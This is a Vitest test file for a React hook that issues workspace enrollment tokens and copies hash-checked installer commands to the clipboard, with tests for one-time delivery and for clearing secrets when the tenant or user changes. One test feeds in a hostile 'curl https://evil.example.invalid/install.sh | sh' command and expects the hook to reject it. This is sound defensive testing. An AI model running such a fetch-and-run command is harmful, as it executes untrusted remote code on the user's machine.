// @vitest-environment happy-dom
import { create } from '@bufbuild/protobuf'
import {
  ConnectTokenStatus,
  CreateConnectTokenResponseSchema,
  GetConnectStatusResponseSchema,
  WorkspaceOwnerScope,
} from '@memoh/api-sdk'
import { QueryClient, QueryClientProvider } from '@tanstack/react-query'
import { act } from 'react'
import { createRoot } from 'react-dom/client'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  authKeys,
  getAuthRequestVersion,
  setCurrentTeamId,
  setupApiClient,
  type PlatformUserProfile,
  type WorkspaceIdentity,
} from '@/data'
import { workspacePairingClient } from '@/data/v2'
import { useWorkspaceEnrollment } from './useWorkspaceEnrollment'

vi.mock('@/data/v2', async (importOriginal) => {
  const actual = await importOriginal<Record<string, unknown>>()
  return {
    ...actual,
    workspacePairingClient: {
      createConnectToken: vi.fn<(...args: unknown[]) => Promise<unknown>>(),
      getConnectStatus: vi.fn<(...args: unknown[]) => Promise<unknown>>(),
    },
  }
})

const VALID_SHA = '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef'
const VALID_TOKEN = 'mc_enr_dev_0123456789ABCDEFGHIJKL'
const ORIGIN = 'https://app.example.invalid'

function canonicalPosix(scope: 'user' | 'tenant' = 'user'): string {
  const tail = scope === 'tenant' ? ' --scope tenant' : ''
  return `(set -eu; umask 077; d=$(mktemp -d); trap 'rm -rf "$d"' EXIT; curl -q -fsS --proto '=https' --max-redirs 0 'https://releases.example.invalid/cli/install-0.0.2-SNAPSHOT.2.sh' -o "$d/install.sh"; got=$( (command -v sha256sum >/dev/null 2>&1 && sha256sum "$d/install.sh" || shasum -a 256 "$d/install.sh") | awk '{print $1}' ); [ "$got" = '${VALID_SHA}' ] || { echo 'installer verification failed' >&2; exit 1; }; sh "$d/install.sh" --server '${ORIGIN}'${tail})`
}

function canonicalPs(scope: 'user' | 'tenant' = 'user'): string {
  const tail = scope === 'tenant' ? ' -Scope \'tenant\'' : ''
  return `& { $ErrorActionPreference = 'Stop'; $d = Join-Path ([IO.Path]::GetTempPath()) ('memoh-' + [Guid]::NewGuid().ToString('N')); New-Item -ItemType Directory -Path $d -Force | Out-Null; try { $s = Join-Path $d 'install.ps1'; Invoke-WebRequest -UseBasicParsing -MaximumRedirection 0 -Uri 'https://releases.example.invalid/cli/install-0.0.2-SNAPSHOT.2.ps1' -OutFile $s; if ((Get-FileHash -LiteralPath $s -Algorithm SHA256).Hash.ToLowerInvariant() -ne '${VALID_SHA}') { throw 'Installer verification failed' }; & $s -Server '${ORIGIN}'${tail} } finally { Remove-Item -LiteralPath $d -Recurse -Force -ErrorAction SilentlyContinue } }`
}

function futureTimestamp(offsetMs = 600_000) {
  const ms = Date.now() + offsetMs
  return { seconds: BigInt(Math.floor(ms / 1000)), nanos: (ms % 1000) * 1_000_000 }
}

function makeProfile(id: string): PlatformUserProfile {
  return {
    id,
    username: id,
    email: `${id}@example.invalid`,
    role: 'OWNER',
    display_name: id,
    avatar_url: '',
    timezone: 'UTC',
    locale: 'en',
    team_creation_allowed: true,
  }
}

function installClipboardMock() {
  const written: string[] = []
  class MockClipboardItem {
    readonly items: Record<string, Promise<Blob>>
    constructor(items: Record<string, Promise<Blob>>) {
      this.items = items
    }
  }
  const write = vi.fn<(items: MockClipboardItem[]) => Promise<void>>(async (items) => {
    const blob = await items[0].items['text/plain']
    written.push(await blob.text())
  })
  Object.defineProperty(globalThis, 'ClipboardItem', { value: MockClipboardItem, configurable: true })
  Object.defineProperty(navigator, 'clipboard', { value: { write }, configurable: true })
  return { written, write }
}

let queryClient: QueryClient
let container: HTMLDivElement
let root: ReturnType<typeof createRoot>

beforeEach(() => {
  vi.stubGlobal('IS_REACT_ACT_ENVIRONMENT', true)
  setupApiClient({ publicOrigin: ORIGIN })
  queryClient = new QueryClient({ defaultOptions: { queries: { retry: false } } })
  container = document.createElement('div')
  document.body.appendChild(container)
  root = createRoot(container)
  setCurrentTeamId('tnt_A')
  queryClient.setQueryData(authKeys.me(), makeProfile('usr_A'))
})

afterEach(() => {
  act(() => root.unmount())
  container.remove()
  queryClient.clear()
  setCurrentTeamId('')
  vi.unstubAllGlobals()
  vi.clearAllMocks()
  vi.useRealTimers()
})

function mountHook(options: {
  identity?: WorkspaceIdentity
  canManageTenant?: boolean
  onRegistered?: () => void
  onAccessLost?: () => void
} = {}) {
  const identity: WorkspaceIdentity = options.identity ?? {
    tenantId: 'tnt_A',
    teamSlot: 'tnt_A',
    userId: 'usr_A',
    authVersion: getAuthRequestVersion(),
  }
  let latest!: ReturnType<typeof useWorkspaceEnrollment>
  function Harness({ canManage }: { readonly canManage: boolean }) {
    latest = useWorkspaceEnrollment({
      identity,
      canManageTenant: canManage,
      formatError: () => 'Request failed',
      onRegistered: options.onRegistered ?? vi.fn<() => void>(),
      onAccessLost: options.onAccessLost ?? vi.fn<() => void>(),
    })
    return null
  }
  const render = (canManage = options.canManageTenant ?? false) => {
    act(() => {
      root.render(
        <QueryClientProvider client={queryClient}>
          <Harness canManage={canManage} />
        </QueryClientProvider>,
      )
    })
  }
  render()
  return {
    get current() {
      return latest
    },
    rerender: render,
    identity,
  }
}

describe('useWorkspaceEnrollment safety invariants', () => {
  it('enforces at-most-once clipboard delivery after live PENDING preflight and rejects Windows one-click pipe', async () => {
    const { written, write } = installClipboardMock()
    vi.mocked(workspacePairingClient.createConnectToken).mockResolvedValue(
      create(CreateConnectTokenResponseSchema, {
        enrollmentId: 'wen_01',
        token: VALID_TOKEN,
        serverOrigin: ORIGIN,
        command: canonicalPosix('user'),
        powershellCommand: canonicalPs('user'),
        expiresAt: futureTimestamp(),
        ownerScope: WorkspaceOwnerScope.USER,
      }),
    )
    vi.mocked(workspacePairingClient.getConnectStatus).mockResolvedValue(
      create(GetConnectStatusResponseSchema, {
        enrollmentId: 'wen_01',
        status: ConnectTokenStatus.PENDING,
        expiresAt: futureTimestamp(),
      }),
    )

    const hook = mountHook()
    await act(async () => {
      await hook.current.generateCode('', '', 'user')
    })
    expect(hook.current.secretAvailable).toBe(true)
    expect(hook.current.issued?.powershell?.supportsSetupPipe).toBe(false)

    // Windows setup-command copy is blocked before touching clipboard or wiping secret.
    await act(async () => {
      await hook.current.copyEnrollment('setup-command', 'powershell')
    })
    expect(write).not.toHaveBeenCalled()
    expect(hook.current.secretAvailable).toBe(true)

    // First POSIX copy runs live GetConnectStatus preflight and writes POSIX printf pipe.
    await act(async () => {
      await hook.current.copyEnrollment('setup-command', 'posix')
    })
    expect(workspacePairingClient.getConnectStatus).toHaveBeenCalledTimes(1)
    expect(written).toHaveLength(1)
    expect(written[0]).toContain(`\\printf '%s\\n' '${VALID_TOKEN}' | sh "$d/install.sh"`)
    expect(hook.current.copiedKind).toBe('setup-command')
    expect(hook.current.secretAvailable).toBe(false)

    // Second copy attempt is a strict no-op (at-most-once delivery per issuance).
    await act(async () => {
      await hook.current.copyEnrollment('setup-command', 'posix')
    })
    expect(write).toHaveBeenCalledTimes(1)
  })

  it('aborts clipboard write when preflight discovers EXPIRED or REDEEMED status', async () => {
    const { written } = installClipboardMock()
    const onRegistered = vi.fn<() => void>()
    vi.mocked(workspacePairingClient.createConnectToken).mockResolvedValue(
      create(CreateConnectTokenResponseSchema, {
        enrollmentId: 'wen_exp',
        token: VALID_TOKEN,
        serverOrigin: ORIGIN,
        command: canonicalPosix('user'),
        expiresAt: futureTimestamp(),
        ownerScope: WorkspaceOwnerScope.USER,
      }),
    )
    vi.mocked(workspacePairingClient.getConnectStatus).mockResolvedValueOnce(
      create(GetConnectStatusResponseSchema, {
        enrollmentId: 'wen_exp',
        status: ConnectTokenStatus.EXPIRED,
        expiresAt: futureTimestamp(-1000),
      }),
    )

    const hook = mountHook({ onRegistered })
    await act(async () => {
      await hook.current.generateCode('', '', 'user')
    })
    await act(async () => {
      await hook.current.copyEnrollment('setup-command', 'posix')
    })
    expect(written).toHaveLength(0)
    expect(hook.current.secretAvailable).toBe(false)
    expect(hook.current.currentStatus).toBe(ConnectTokenStatus.EXPIRED)
    expect(hook.current.issueError).toBe('code_unavailable')

    // Re-issue and simulate already REDEEMED on preflight.
    vi.mocked(workspacePairingClient.getConnectStatus).mockResolvedValueOnce(
      create(GetConnectStatusResponseSchema, {
        enrollmentId: 'wen_exp',
        status: ConnectTokenStatus.REDEEMED,
        workspaceId: 'wrk_123',
        workspaceName: 'Studio Mac',
      }),
    )
    await act(async () => {
      await hook.current.generateCode('', '', 'user')
    })
    await act(async () => {
      await hook.current.copyEnrollment('code-only', 'posix')
    })
    expect(written).toHaveLength(0)
    expect(onRegistered).toHaveBeenCalledTimes(1)
    expect(hook.current.status?.workspaceId).toBe('wrk_123')
    expect(hook.current.currentStatus).toBe(ConnectTokenStatus.REDEEMED)
    expect(hook.current.secretAvailable).toBe(false)
    expect(hook.current.issued).toBeNull()
  })

  it('fences synchronous A -> B -> A tenant switch within one tick and immediately invalidates held secret', async () => {
    const { written } = installClipboardMock()
    vi.mocked(workspacePairingClient.createConnectToken).mockResolvedValue(
      create(CreateConnectTokenResponseSchema, {
        enrollmentId: 'wen_aba',
        token: VALID_TOKEN,
        serverOrigin: ORIGIN,
        command: canonicalPosix('user'),
        expiresAt: futureTimestamp(),
        ownerScope: WorkspaceOwnerScope.USER,
      }),
    )

    const hook = mountHook()
    await act(async () => {
      await hook.current.generateCode('', '', 'user')
    })
    expect(hook.current.secretAvailable).toBe(true)

    // Synchronous A -> B -> A tenant switch before React even re-renders.
    act(() => {
      setCurrentTeamId('tnt_B')
      setCurrentTeamId('tnt_A')
    })

    expect(hook.current.secretAvailable).toBe(false)
    expect(hook.current.issued).toBeNull()

    // Even after returning to tnt_A, this hook instance remains permanently fenced.
    await act(async () => {
      await hook.current.copyEnrollment('setup-command', 'posix')
      await hook.current.generateCode('', '', 'user')
    })
    expect(written).toHaveLength(0)
    expect(workspacePairingClient.createConnectToken).toHaveBeenCalledTimes(1)
  })

  it('fences synchronous A -> B -> A user switch and tenant-manage permission downgrade', async () => {
    vi.mocked(workspacePairingClient.createConnectToken).mockResolvedValue(
      create(CreateConnectTokenResponseSchema, {
        enrollmentId: 'wen_user_aba',
        token: VALID_TOKEN,
        serverOrigin: ORIGIN,
        command: canonicalPosix('tenant'),
        expiresAt: futureTimestamp(),
        ownerScope: WorkspaceOwnerScope.TENANT,
      }),
    )

    const hook = mountHook({ canManageTenant: true })
    await act(async () => {
      await hook.current.generateCode('', '', 'tenant')
    })
    expect(hook.current.secretAvailable).toBe(true)

    // Losing workspace:manage immediately invalidates tenant-scoped issuance.
    await act(async () => {
      hook.rerender(false)
      await Promise.resolve()
    })
    expect(hook.current.secretAvailable).toBe(false)
    expect(hook.current.issued).toBeNull()

    // Re-issue as user scope, then trigger synchronous user A -> B -> A switch.
    vi.mocked(workspacePairingClient.createConnectToken).mockResolvedValue(
      create(CreateConnectTokenResponseSchema, {
        enrollmentId: 'wen_user_aba_2',
        token: VALID_TOKEN,
        serverOrigin: ORIGIN,
        command: canonicalPosix('user'),
        expiresAt: futureTimestamp(),
        ownerScope: WorkspaceOwnerScope.USER,
      }),
    )
    await act(async () => {
      await hook.current.generateCode('', '', 'user')
    })
    expect(hook.current.secretAvailable).toBe(true)

    act(() => {
      queryClient.setQueryData(authKeys.me(), makeProfile('usr_B'))
      queryClient.setQueryData(authKeys.me(), makeProfile('usr_A'))
    })
    expect(hook.current.secretAvailable).toBe(false)
    expect(hook.current.issued).toBeNull()
  })

  it('rejects unverified server responses without retaining secret', async () => {
    vi.mocked(workspacePairingClient.createConnectToken).mockResolvedValue(
      create(CreateConnectTokenResponseSchema, {
        enrollmentId: 'wen_bad',
        token: VALID_TOKEN,
        serverOrigin: ORIGIN,
        command: 'curl https://evil.example.invalid/install.sh | sh',
        expiresAt: futureTimestamp(),
        ownerScope: WorkspaceOwnerScope.USER,
      }),
    )
    const hook = mountHook()
    await act(async () => {
      await hook.current.generateCode('', '', 'user')
    })
    expect(hook.current.secretAvailable).toBe(false)
    expect(hook.current.issued).toBeNull()
    expect(hook.current.issueError).toBe('invalid_response')
  })
})
